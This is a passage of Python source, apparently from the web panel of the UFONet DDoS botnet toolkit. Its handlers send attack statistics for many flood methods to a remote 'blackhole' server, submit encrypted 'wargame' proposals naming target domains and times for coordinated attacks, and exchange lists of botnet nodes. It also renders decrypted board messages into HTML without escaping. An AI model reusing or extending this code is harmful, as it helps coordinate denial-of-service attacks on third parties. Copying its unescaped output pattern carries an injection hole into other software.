                    stream = str(nickname)+grid_msg_sep+str(ranking)+grid_msg_sep+str(chargo)+grid_msg_sep+str(dorking)+grid_msg_sep+str(transferred)+grid_msg_sep+str(max_chargo)+grid_msg_sep+str(missions)+grid_msg_sep+str(attacks)+grid_msg_sep+str(loic)+grid_msg_sep+str(loris)+grid_msg_sep+str(ufosyn)+grid_msg_sep+str(spray)+grid_msg_sep+str(smurf)+grid_msg_sep+str(xmas)+grid_msg_sep+str(nuke)+grid_msg_sep+str(tachyon)+grid_msg_sep+str(monlist)+grid_msg_sep+str(fraggle)+grid_msg_sep+str(sniper)+grid_msg_sep+str(ufoack)+grid_msg_sep+str(uforst)+grid_msg_sep+str(droper)+grid_msg_sep+str(overlap)+grid_msg_sep+str(pinger)+grid_msg_sep+str(ufoudp)+grid_msg_sep+str(_new_vals['memcached'])+grid_msg_sep+str(_new_vals['chargen'])+grid_msg_sep+str(_new_vals['cldap'])+grid_msg_sep+str(_new_vals['ssdp'])+grid_msg_sep+str(_new_vals['qotd'])+grid_msg_sep+str(_new_vals['tftp'])+grid_msg_sep+str(_new_vals['wsdisco'])+grid_msg_sep+str(_new_vals['coap'])+grid_msg_sep+str(_new_vals['mssql'])+grid_msg_sep+str(_new_vals['arms'])+grid_msg_sep+str(_new_vals['plex'])+grid_msg_sep+str(_new_vals['netbios'])+grid_msg_sep+str(_new_vals['ripv1'])+grid_msg_sep+str(_new_vals['middlebox'])+grid_msg_sep+str(_new_vals['slowread'])+grid_msg_sep+str(_new_vals['goldeneye'])+grid_msg_sep+str(_new_vals['rapidreset'])+grid_msg_sep+str(_new_vals['finflood'])+grid_msg_sep+str(contact)+grid_msg_sep+str(id)
                    try: 
                        host = blackhole_ip
                        cport = 9992 # port used by mothership grider (server side script)
                        gs = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        gs.settimeout(5.0)
                        gs.connect((host, cport))
                        gs.send(stream.encode())
                        gs.close()
                        try: # download latest grid after submit
                            grid = urllib.request.urlopen('http://'+blackhole_ip+'/ufonet/grid.txt').read().decode('utf-8')
                            f = open(self.grid_file, "w") # write updates to grid.txt
                            f.write(grid)
                            f.close()
                        except (OSError, socket.error, ssl.SSLError, urllib.error.URLError, http.client.HTTPException, UnicodeDecodeError, ValueError):
                            pass
                        grid_trans = "[Info] [AI] Statistics transferred! -> [OK!]\n"
                    except (OSError, socket.error, ssl.SSLError):
                        grid_trans = "[Error] [AI] Something wrong uploading statistics. Try it again...\n"
                except (OSError, ValueError, IndexError, KeyError, AttributeError, TypeError):
                    grid_trans = "[Error] [AI] Something wrong uploading statistics. Try it again...\n"
            end_mark = "\n[Info] [AI] End of transmission. -> [Refreshing!]"
            f = open("/tmp/out", "w")
            f.write(grid_trans)
            f.write(end_mark)
            f.close()
        if page == "/cmd_transfer_grid_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_transfer_grid_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_transfer_wargame":
            self.pages["/cmd_transfer_wargame"] = "<pre>Waiting for 'blackhole' connection...</pre>"
            blackhole_ip = pGet["wargames_source2"]
            blackhole_ip = urllib.parse.unquote(blackhole_ip)
            try:
                wargames_enckey = pGet["wargames_enckey"]
            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                wargames_enckey = ""
            wargames_creation = strftime("%d-%m-%Y %H:%M:%S", gmtime())
            wargames_target = pGet["wargames_target"].replace(" ","/")
            wargames_target=urllib.parse.unquote(wargames_target)
            if wargames_target.startswith("http://") or wargames_target.startswith("https://"): # parse proposed target url
                t = urlparse(wargames_target)
                wargames_target = t.netloc
            else:
                wargames_trans = "[Error] [AI] Proposed target hasn't a correct format!. Try it again...\n"
                wargames_enckey = ""
            if wargames_target.startswith("www."):
                wargames_target = wargames_target.replace("www.","")
            wargames_estimated = pGet["wargames_estimated"]
            try:
                wargames_creation = strptime(wargames_creation, "%d-%m-%Y %H:%M:%S")
                wargames_estimated = strptime(wargames_estimated, "%d-%m-%Y %H:%M:%S")
                if (wargames_creation > wargames_estimated) == True: # parse bad dates
                    wargames_trans = "[Error] [AI] Date time should be major than creation time. Try it again...\n"
                    wargames_enckey = ""
            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                wargames_trans = "[Error] [AI] Date time is not using a correct format!. Try it again...\n"
                wargames_enckey = ""
            end_mark = "\n[Info] [AI] End of transmission. -> [Refreshing!]"
            if wargames_enckey != "": # stream creation + encryption + package send
                wargames_creation = strftime("%d-%m-%Y %H:%M:%S", wargames_creation)
                wargames_estimated = strftime("%d-%m-%Y %H:%M:%S", wargames_estimated)
                try:
                    self.encrypt(wargames_enckey, wargames_creation)
                    if self.encryptedtext:
                        wargames_creation = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    self.encrypt(wargames_enckey, wargames_target)
                    if self.encryptedtext:
                        wargames_target = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer 
                    self.encrypt(wargames_enckey, wargames_estimated)
                    if self.encryptedtext:
                        wargames_estimated = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    stream = str(wargames_creation)+wargames_msg_sep+str(wargames_target)+wargames_msg_sep+str(wargames_estimated)
                    try: 
                        host = blackhole_ip
                        cport = 9992 # port used by mothership grider (server side script)
                        gs = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        gs.settimeout(5.0)
                        gs.connect((host, cport))
                        gs.send(stream.encode())
                        gs.close()
                        try: # download latest wargames after submit
                            wargames = urllib.request.urlopen('http://'+blackhole_ip+'/ufonet/wargames.txt').read().decode('utf-8')
                            f = open(self.wargames_file, "w") # write updates to wargames.txt
                            f.write(wargames)
                            f.close()
                        except (OSError, socket.error, ssl.SSLError, urllib.error.URLError, http.client.HTTPException, UnicodeDecodeError, ValueError):
                            pass
                        wargames_trans = "[Info] [AI] Wargame transferred! -> [OK!]\n"
                    except (OSError, socket.error, ssl.SSLError):
                        wargames_trans = "[Error] [AI] Something wrong uploading wargame. Try it again...\n"
                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                    wargames_trans = "[Error] [AI] Something wrong uploading wargame. Try it again...\n"
            end_mark = "\n[Info] [AI] End of transmission. -> [Refreshing!]"
            f = open("/tmp/out", "w")
            f.write(wargames_trans)
            f.write(end_mark)
            f.close()
        if page == "/cmd_transfer_wargame_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_transfer_wargame_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_transfer_link":
            self.pages["/cmd_transfer_link"] = "<pre>Waiting for 'blackhole' connection...</pre>"
            blackhole_ip = pGet["link_source2"]
            blackhole_ip = urllib.parse.unquote(blackhole_ip)
            try:
                link_enckey = pGet["link_enckey"]
            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                link_enckey = ""
            link_creation = strftime("%d-%m-%Y %H:%M:%S", gmtime())
            link_url = pGet["link_url"].replace(" ","/")
            link_url=urllib.parse.unquote(link_url)
            if link_url.startswith("http://") or link_url.startswith("https://"): # parse proposed link
                pass
            else:
                links_trans = "[Error] [AI] Proposed link hasn't a correct format!. Try it again...\n"
                link_enckey = ""
            if link_url.startswith("www."):
                link_url = link_url.replace("www.","")
            link_topic = pGet["link_topic"]
            end_mark = "\n[Info] [AI] End of transmission. -> [Refreshing!]"
            if link_enckey != "": # stream creation + encryption + package send
                try:
                    self.encrypt(link_enckey, link_creation)
                    if self.encryptedtext:
                        link_creation = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    self.encrypt(link_enckey, link_url)
                    if self.encryptedtext:
                        link_url = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer 
                    self.encrypt(link_enckey, link_topic)
                    if self.encryptedtext:
                        link_topic = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    stream = str(link_creation)+links_msg_sep+str(link_url)+links_msg_sep+str(link_topic)
                    try: 
                        host = blackhole_ip
                        cport = 9992 # port used by mothership grider (server side script)
                        gs = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        gs.settimeout(5.0)
                        gs.connect((host, cport))
                        gs.send(stream.encode())
                        gs.close()
                        try: # download latest links after submit
                            links = urllib.request.urlopen('http://'+blackhole_ip+'/ufonet/links.txt').read().decode('utf-8')
                            f = open(self.links_file, "w") # write updates to links.txt
                            f.write(links)
                            f.close()
                        except (OSError, socket.error, ssl.SSLError, urllib.error.URLError, http.client.HTTPException, UnicodeDecodeError, ValueError):
                            pass
                        links_trans = "[Info] [AI] Link transferred! -> [OK!]\n"
                    except (OSError, socket.error, ssl.SSLError):
                        links_trans = "[Error] [AI] Something wrong uploading link. Try it again...\n"
                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                    links_trans = "[Error] [AI] Something wrong uploading link. Try it again...\n"
            end_mark = "\n[Info] [AI] End of transmission. -> [Refreshing!]"
            f = open("/tmp/out", "w")
            f.write(links_trans)
            f.write(end_mark)
            f.close()
        if page == "/cmd_transfer_link_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_transfer_link_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_transfer_stream":
            self.pages["/cmd_transfer_stream"] = "<pre>Waiting for 'blackhole' connection...</pre>"
            blackhole_ip = pGet["stream_source2"]
            blackhole_ip = urllib.parse.unquote(blackhole_ip)
            try:
                stream_enckey = pGet["stream_enckey"]
            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                stream_enckey = ""
            stream_creation = strftime("%d-%m-%Y %H:%M:%S", gmtime())
            stream_url = pGet["stream_url"].replace(" ","/")
            stream_url=urllib.parse.unquote(stream_url)
            if stream_url.startswith("http://") or stream_url.startswith("https://"): # parse proposed stream
                pass
            else:
                streams_trans = "[Error] [AI] Proposed stream hasn't a correct format!. Try it again...\n"
                stream_enckey = ""
            if stream_url.startswith("www."):
                stream_url = stream_url.replace("www.","")
            stream_topic = pGet["stream_topic"]
            end_mark = "\n[Info] [AI] End of transmission. -> [Refreshing!]"
            if stream_enckey != "": # stream creation + encryption + package send
                try:
                    self.encrypt(stream_enckey, stream_creation)
                    if self.encryptedtext:
                        stream_creation = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    self.encrypt(stream_enckey, stream_url)
                    if self.encryptedtext:
                        stream_url = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer 
                    self.encrypt(stream_enckey, stream_topic)
                    if self.encryptedtext:
                        stream_topic = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    stream = str(stream_creation)+streams_msg_sep+str(stream_url)+streams_msg_sep+str(stream_topic)
                    try: 
                        host = blackhole_ip
                        cport = 9992 # port used by mothership grider (server side script)
                        gs = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        gs.settimeout(5.0)
                        gs.connect((host, cport))
                        gs.send(stream.encode())
                        gs.close()
                        try: # download latest links after submit
                            streams = urllib.request.urlopen('http://'+blackhole_ip+'/ufonet/streams.txt').read().decode('utf-8')
                            f = open(self.streams_file, "w") # write updates to streams.txt
                            f.write(streams)
                            f.close()
                        except (OSError, socket.error, ssl.SSLError, urllib.error.URLError, http.client.HTTPException, UnicodeDecodeError, ValueError):
                            pass
                        streams_trans = "[Info] [AI] Stream transferred! -> [OK!]\n"
                    except (OSError, socket.error, ssl.SSLError):
                        streams_trans = "[Error] [AI] Something wrong uploading stream. Try it again...\n"
                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                    streams_trans = "[Error] [AI] Something wrong uploading stream. Try it again...\n"
            end_mark = "\n[Info] [AI] End of transmission. -> [Refreshing!]"
            f = open("/tmp/out", "w")
            f.write(streams_trans)
            f.write(end_mark)
            f.close()
        if page == "/cmd_transfer_stream_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_transfer_stream_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_transfer_globalnet":
            self.pages["/cmd_transfer_globalnet"] = "<pre>Waiting for 'blackhole' connection...</pre>"
            blackhole_ip = pGet["globalnet_source2"]
            globalnet_deckey = crypto_key
            nodec_text = "*** [This message cannot be solved with that KEY...]"
            blackhole_ip = urllib.parse.unquote(blackhole_ip)
            blackhole_flag = False # used to check for repetitions
            blackhole_ip_list = [] # used to check for repetitions
            self.list_globalnet_rev = reversed(self.list_globalnet) # order by DESC
            for m in self.list_globalnet_rev: # list = owner, comment, warping, ip
                if globalnet_msg_sep in m:
                    m = m.split(globalnet_msg_sep)
                    globalnet_owner = m[0] # owner
                    self.decrypt(globalnet_deckey, globalnet_owner)
                    if self.decryptedtext:
                        globalnet_owner = self.decryptedtext
                    else:
                        globalnet_owner = nodec_text
                    self.decryptedtext = "" # clean decryptedtext buffer
                    globalnet_comment = m[1] # comment
                    self.decrypt(globalnet_deckey, globalnet_comment)
                    if self.decryptedtext:
                        globalnet_comment = self.decryptedtext
                    else:
                        globalnet_comment = nodec_text
                    self.decryptedtext = "" # clean decryptedtext buffer
                    globalnet_warp = m[2] # warp
                    self.decrypt(globalnet_deckey, globalnet_warp)
                    if self.decryptedtext:
                        globalnet_warp = self.decryptedtext
                    else:
                        globalnet_warp = nodec_text
                    if globalnet_warp == "OFF":
                        warp_color = "pink"
                    elif globalnet_warp == "ON1":
                        warp_color = "orange"
                    else: # ON2
                        warp_color = "blue"
                    self.decryptedtext = "" # clean decryptedtext buffer
                    globalnet_ip = m[3] # ip
                    self.decrypt(globalnet_deckey, globalnet_ip)
                    if self.decryptedtext:
                        globalnet_ip = self.decryptedtext
                    else:
                        globalnet_ip = nodec_text
                    self.decryptedtext = "" # clean decryptedtext buffer
                    if globalnet_ip == blackhole_ip: # only add NEW blackholes into the list
                        blackhole_flag = True
                    else:
                        if globalnet_ip in blackhole_ip_list:
                            blackhole_flag = True
                        else:
                            blackhole_ip_list.append(globalnet_ip)
            try:
                globalnet_enckey = pGet["globalnet_enckey"]
            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                globalnet_enckey = ""
            globalnet_owner = pGet["globalnet_owner"]
            if len(globalnet_owner) < 3 or len(globalnet_owner) > 12: # default owner
                globalnet_owner = "Anonymous"
            globalnet_comment = pGet["globalnet_comment"]
            if len(globalnet_comment) < 3 or len(globalnet_comment) > 90: # default comment
                globalnet_comment = "-"
            globalnet_warp = pGet["globalnet_warp"]
            globalnet_ip = "Unknown!"
            for _svc in (check_ip_service1, check_ip_service2, check_ip_service3):
                try:
                    _txt = requests.get(_svc, timeout=5).text.strip()
                    if re.match(r'^\d+\.\d+\.\d+\.\d+$', _txt):
                        globalnet_ip = _txt
                        break
                except Exception:
                    continue
            if blackhole_flag == False: # only add NEW blackholes/IPs into the list
                if globalnet_enckey != "": # stream creation + encryption + package send
                    try:
                        self.encrypt(globalnet_enckey, globalnet_owner)
                        if self.encryptedtext:
                            globalnet_owner = self.encryptedtext
                        self.encryptedtext = "" # clean encryptedtext buffer
                        self.encrypt(globalnet_enckey, globalnet_comment)
                        if self.encryptedtext:
                            globalnet_comment = self.encryptedtext
                        self.encryptedtext = "" # clean encryptedtext buffer 
                        self.encrypt(globalnet_enckey, globalnet_warp)
                        if self.encryptedtext:
                            globalnet_warp = self.encryptedtext
                        self.encryptedtext = "" # clean encryptedtext buffer
                        self.encrypt(globalnet_enckey, globalnet_ip)
                        if self.encryptedtext:
                            globalnet_ip = self.encryptedtext
                        self.encryptedtext = "" # clean encryptedtext buffer
                        stream = str(globalnet_owner)+globalnet_msg_sep+str(globalnet_comment)+globalnet_msg_sep+str(globalnet_warp)+globalnet_msg_sep+str(globalnet_ip)
                        try: 
                            host = blackhole_ip
                            cport = 9992 # port used by mothership grider (server side script)
                            gs = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                            gs.settimeout(5.0)
                            gs.connect((host, cport))
                            gs.send(stream.encode())
                            gs.close()
                            try: # download latest globalnet after submit
                                globalnet = urllib.request.urlopen('http://'+blackhole_ip+'/ufonet/globalnet.txt').read().decode('utf-8')
                                f = open(self.globalnet_file, "w") # write updates to globalnet.txt
                                f.write(globalnet)
                                f.close()
                            except (OSError, socket.error, ssl.SSLError, urllib.error.URLError, http.client.HTTPException, UnicodeDecodeError, ValueError):
                                pass
                            globalnet_trans = "[Info] [AI] Location transferred! -> [OK!]\n"
                        except (OSError, socket.error, ssl.SSLError):
                            globalnet_trans = "[Error] [AI] Something wrong uploading location. Try it again...\n"
                    except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                        globalnet_trans = "[Error] [AI] Something wrong uploading location. Try it again...\n"
            else: # blackhole/ip is into 'globalnet.txt' file
                globalnet_trans = "[Error] [AI] Your 'Blackhole/IP' is currently into the list. Aborting...\n"
            end_mark = "\n[Info] [AI] End of transmission. -> [Refreshing!]"
            f = open("/tmp/out", "w")
            f.write(globalnet_trans)
            f.write(end_mark)
            f.close()
        if page == "/cmd_transfer_globalnet_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_transfer_globalnet_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_sync_board":
            self.pages["/cmd_sync_board"] = "<pre>Waiting for 'blackhole' reply...</pre>"
            blackhole_ip = pGet["board_source"]
            blackhole_ip = urllib.parse.unquote(blackhole_ip)
            try:
                board = urllib.request.urlopen('http://'+blackhole_ip+'/ufonet/board.txt').read().decode('utf-8')
                f = open(self.board_file, "w") # write updates to board.txt
                f.write(board)
                f.close()
                self.board_text = board
            except (OSError, socket.error, ssl.SSLError, urllib.error.URLError, http.client.HTTPException, UnicodeDecodeError, ValueError):
                board = "[Error] [AI] Something wrong downloading. Try it again or using another source...\n"
            end_mark = "\n[Info] [AI] End of transmission. -> [Refreshing!]"
            f = open("/tmp/out", "w")
            f.write(str(board))
            f.write(end_mark)
            f.close()
        if page == "/cmd_sync_board_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                stream = f.read()
                stream = re.sub("(.{100})", "\\1\n", stream, 0, re.DOTALL) # regex magics! (set visual stream to 100 chars after \n)
                self.pages["/cmd_sync_board_update"] = "<pre>"+stream+"<pre>"
        if page == "/cmd_send_message_board":
            self.pages["/cmd_send_message_board"] = "<pre>Waiting for 'blackhole' connection...</pre>"
            blackhole_ip = pGet["board_source"]
            blackhole_ip = urllib.parse.unquote(blackhole_ip)
            try:
                board_key = pGet["board_key"]
            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                board_key = ""
            try:
                board_topic = pGet["board_topic"]
            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                board_topic = ""
            try:
                board_message = pGet["stream_txt"]
            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                board_message = ""
            end_mark = "\n[Info] [AI] End of transmission. -> [Refreshing!]"
            if board_key != "" or board_topic != "" or board_message != "": # stream creation (topic | icon | nick | id | comment) + encryption (board_key) + package send (default blackhole)
                try:  
                    board_json_file = open(self.mothership_boardcfg_file, "r") # extract board profile conf
                    board_data = json.load(board_json_file)
                    board_json_file.close()         
                    board_nickname = board_data["profile_nick"]
                    self.encrypt(board_key, board_nickname)
                    if self.encryptedtext:
                        board_nickname = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer 
                    board_icon = board_data["profile_icon"]
                    board_icon = board_icon.replace("link", "") # keep just icon number
                    board_id = board_data["profile_token"] 
                    self.encrypt(board_key, board_message)
                    if self.encryptedtext:
                        board_message = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    if board_topic == "general":
                        board_topic = 1
                    elif board_topic == "opsec":
                        board_topic = 2
                    elif board_topic == "faq":
                        board_topic = 3
                    elif board_topic == "bugs":
                        board_topic = 4  
                    elif board_topic == "media":
                        board_topic = 5            
                    else:
                        board_topic = 1
                    stream = str(board_topic)+board_msg_sep+str(board_icon)+board_msg_sep+str(board_nickname)+board_msg_sep+str(board_id)+board_msg_sep+str(board_message)
                    try: 
                        host = blackhole_ip
                        cport = 9992 # port used by mothership grider (server side script)
                        gs = socket.socket(socket.AF_INET, socket.SOCK_STREAM) 
                        gs.settimeout(30)
                        gs.connect((host, cport))
                        gs.send(stream.encode())
                        gs.close()
                        try: # download latest board after submit
                            board = urllib.request.urlopen('http://'+blackhole_ip+'/ufonet/board.txt').read().decode('utf-8')
                            f = open(self.board_file, "w") # write updates to board.txt
                            f.write(board)
                            f.close()
                        except (OSError, socket.error, ssl.SSLError, urllib.error.URLError, http.client.HTTPException, UnicodeDecodeError, ValueError):
                            pass
                        board_trans = "[Info] [AI] The message has been sent! -> [OK!]\n"
                    except (OSError, socket.error, ssl.SSLError):
                        board_trans = "[Error] [AI] Something wrong sending message to the board. Try it again...\n"
                except (OSError, ValueError, IndexError, KeyError, AttributeError, TypeError):
                    board_trans = "[Error] [AI] Something wrong sending message to the board. Try it again...\n"
            f = open("/tmp/out", "w")
            f.write(board_trans)
            f.write(end_mark)
            f.close()
        if page == "/cmd_send_message_board_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_send_message_board_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_decrypt":
            self.pages["/cmd_decrypt"] = "<pre>Waiting for decrypting results...</pre>"
            try:
                news_key = pGet["news_key"]
            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                news_key = ""
            try:
                missions_key = pGet["missions_key"]
            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                missions_key = ""
            end_mark = "\n[Info] [AI] End of decryption."
            if news_key != "": # news decryption
                self.decrypted_news = []
                nodec_text = "*** [This message cannot be solved with that KEY...]"
                news_key = pGet["news_key"]
                for news_text in self.list_news:
                    self.decrypt(news_key, news_text)
                    if self.decryptedtext:
                        if len(self.decryptedtext) < 2:
                            self.decrypted_news.append(nodec_text)
                        else:
                            self.decrypted_news.append(self.decryptedtext)
                    else:
                        self.decrypted_news.append(nodec_text)
                    self.decryptedtext = "" # clean decryptedtext buffer
                f = open("/tmp/out", "w")
                num_news = 0 # news counter
                for m in self.decrypted_news:
                    num_news = num_news + 1
                    f.write("["+str(num_news)+"] " + str(m)+"\n")
                f.write(end_mark)
                f.close()
            else:
                if missions_key != "": # missions decryption
                    self.decrypted_missions = []
                    nodec_text = "*** [This message cannot be solved with that KEY...]"
                    missions_key = pGet["missions_key"]
                    for missions_text in self.list_missions:
                        self.decrypt(missions_key, missions_text)
                        if self.decryptedtext:
                            if len(self.decryptedtext) < 2:
                                self.decrypted_missions.append(nodec_text)
                            else:
                                self.decrypted_missions.append(self.decryptedtext)
                        else:
                            self.decrypted_missions.append(nodec_text)
                        self.decryptedtext = "" # clean decryptedtext buffer
                    f = open("/tmp/out", "w")
                    num_mission = 0 # missions counter
                    for m in self.decrypted_missions:
                        num_mission = num_mission + 1
                        f.write("["+str(num_mission)+"] " + str(m)+"\n") 
                    f.write(end_mark)
                    f.close()
                else: # blackholes (nodes) decryption + data showing
                    self.decrypted_blackholes = []
                    nodec_text = "*** [This message cannot be solved with that key...]"
                    blackhole_key = pGet["blackhole_key"]
                    for blackholes_text in self.list_blackholes:
                        self.decrypt(blackhole_key, blackholes_text)
                        if self.decryptedtext:
                            self.decrypted_blackholes.append(self.decryptedtext)
                        else:
                            self.decrypted_blackholes.append(nodec_text)
                        self.decryptedtext = "" # clean decryptedtext buffer
                    f = open("/tmp/out", "w")
                    num_blackholes = 0 # blackholes counter
                    single_ip_num = 0
                    for b in self.decrypted_blackholes:
                        num_blackholes = num_blackholes + 1
                        if blackhole_sep in b: # IP | Mode | Comment | Actions
                            s = b.rsplit(blackhole_sep, 1)[0]
                            ip = str(s.rsplit(blackhole_sep, 1)[0])
                            single_ip = ip.replace("IP:","")
                            single_ip_num = single_ip_num + 1
                            mode = str(s.rsplit(blackhole_sep, 1)[1])
                            if mode == "D": # Download only mode
                                mode = "<input type='hidden' name='down_ip_"+str(single_ip_num)+"' id='down_ip_"+str(single_ip_num)+"' value='"+single_ip+"'><button onclick='Download_Botnet_IP("+str(single_ip_num)+")'>Download</button>"
                            elif mode == "U": # Upload only mode
                                mode = "<input type='hidden' name='up_ip_"+str(single_ip_num)+"' id='up_ip_"+str(single_ip_num)+"' value='"+single_ip+"'><button onclick='Upload_Botnet_IP("+str(single_ip_num)+")'>Upload</button>"
                            else: # Download/Upload mode
                                mode = "<input type='hidden' name='down_ip_"+str(single_ip_num)+"' id='down_ip_"+str(single_ip_num)+"' value='"+single_ip+"'><button onclick='Download_Botnet_IP("+str(single_ip_num)+")'>Download</button>" + " - " + "<input type='hidden' name='up_ip_"+str(single_ip_num)+"' id='up_ip_"+str(single_ip_num)+"' value='"+single_ip+"'><button onclick='Upload_Botnet_IP("+str(single_ip_num)+")'>Upload</button>"
                            comment = str(b.rsplit(blackhole_sep, 1)[1])
                            b = ip + " " + blackhole_sep + " Botnet: " + mode + " " + blackhole_sep + " Comment: " + comment
                            f.write("["+str(num_blackholes)+"] " + str(b)+"\n")
                        else:
                            f.write("["+str(num_blackholes)+"] " + str(b)+"\n")
                    f.write(end_mark)
                    f.close()
        if page == "/cmd_decrypt_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_decrypt_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/news":
            self.pages["/news"] = self.html_news()
        if page == "/tv":
            self.pages["/tv"] = self.html_tv()
        if page == "/missions":
            self.pages["/missions"] = self.html_missions()
        if page == "/board":
            self.pages["/board"] = self.html_board()
        if page == "/grid":
            self.pages["/grid"] = self.html_grid()
        if page == "/wargames":
            self.pages["/wargames"] = self.html_wargames()
        if page == "/links":
            self.pages["/links"] = self.html_links()
        if page == "/streams":
            self.pages["/streams"] = self.html_streams()
        if page == "/games":
            self.pages["/games"] = self.html_games()
        if page == "/spaceinvaders":
            self.pages["/spaceinvaders"] = self.html_spaceinvaders()
        if page == "/browser":
            self.pages["/browser"] = self.html_browser()
        if page == "/radar":
            self.pages["/radar"] = self.html_globalnet()
        if page == "/grid_profile":
            if pGet=={}:
                self.pages["/grid_profile"] = self.html_grid_profile()
            else:
                self.save_grid(pGet)
                self.pages["/grid_profile"] = self.html_grid_profile_submit()
        if page == "/board_profile":
            if pGet  =={}:
                self.pages["/board_profile"] = self.html_board_profile()
            else:
                self.save_profile(pGet)
                self.pages["/board_profile"] = self.html_board_profile_submit()
        if page == "/board_remove":
            self.pages["/board_remove"] = self.html_board_remove()
        if page == "/grid_remove":
            self.pages["/grid_remove"] = self.html_grid_remove()
        if page == "/cmd_decrypt_moderator_board":
            self.pages["/cmd_decrypt_moderator_board"] = "<pre>Waiting for decrypting results...</pre>"
            try:
                board_key = pGet["board_key"]
            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                board_key = ""
            try:
                filter = pGet["filter"]
            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                filter = ""
            end_mark = "\n[Info] [AI] End of decryption."
            if board_key != "": # board decryption
                nodec_text = "***[ENCRYPTED WITH OTHER KEY]"
                f = open("/tmp/out", "w")
                b = "<center><table border='1' cellpadding='10' cellspacing='5' align=center>"
                f.write(str(b)+"\n")
                self.list_moderator_rev = reversed(self.list_moderator) # order by DESC
                for m in self.list_moderator_rev: # msg = topic | icon | nick | id | comment
                    if board_msg_sep in m:
                        m = m.split(board_msg_sep)
                        topic = m[0] # topic
                        t = m[1] # icon
                        n = m[2] # nick
                        g = m[3] # id
                        l = m[4] # comment
                        if topic == "1":
                            topic = "/GENERAL"
                        elif topic == "2":
                            topic = "/#OPSEC "
                        elif topic == "3":
                            topic = "/FAQ    "
                        elif topic == "4":
                            topic = "/BUGS   "
                        elif topic == "5":
                            topic = "/MEDIA  "
                        else:
                            topic = "/BUGS[!]"
                        operator_img = open("core/images/crew/link"+str(t)+".txt").read()
                        icon = "<img src='data:image/png;base64,"+str(operator_img)+"'>"
                        self.decrypt(board_key, n)
                        if self.decryptedtext:
                            nick = self.decryptedtext
                        else:
                            nick = 'Anonymous' # We are legion!
                        try:
                            nick = nick.decode('latin-1') # parsing for "her.man.xs-latino"
                        except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                            pass
                        if len(nick) < 3:
                            nick = 'Anonymous'
                        self.decryptedtext = "" # clean decryptedtext buffer
                        id = str(g)[0:6] # only show 6 chars from personal ID (obfuscation)
                        self.decrypt(board_key, l)
                        if self.decryptedtext:
                            msg = self.decryptedtext
                        else:
                            msg = nodec_text
                        try:
                            msg = msg.decode('latin-1')
                        except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                            pass
                        if len(msg) < 2:
                            msg = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        if filter in topic or filter == "ALL": # filter content by user selection                            
                            b = "<tr valign=top><td align=center>" + str(icon) + "<br>"+str(nick)+"</td><td>"
                            b += "<font size=+2>"+str(topic)+"</font>"
                            b += "<br>by "+str(nick)+"<br><br>"
                            b += str(msg) + "</td></tr>"
                            f.write(str(b)+"\n")
                        else:
                            pass
                    else: # not valid stream data
                        pass 
                b="</table>"
                f.write(str(b)+"\n")
                f.write(end_mark)
                f.close()  
        if page == "/cmd_decrypt_moderator_board_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
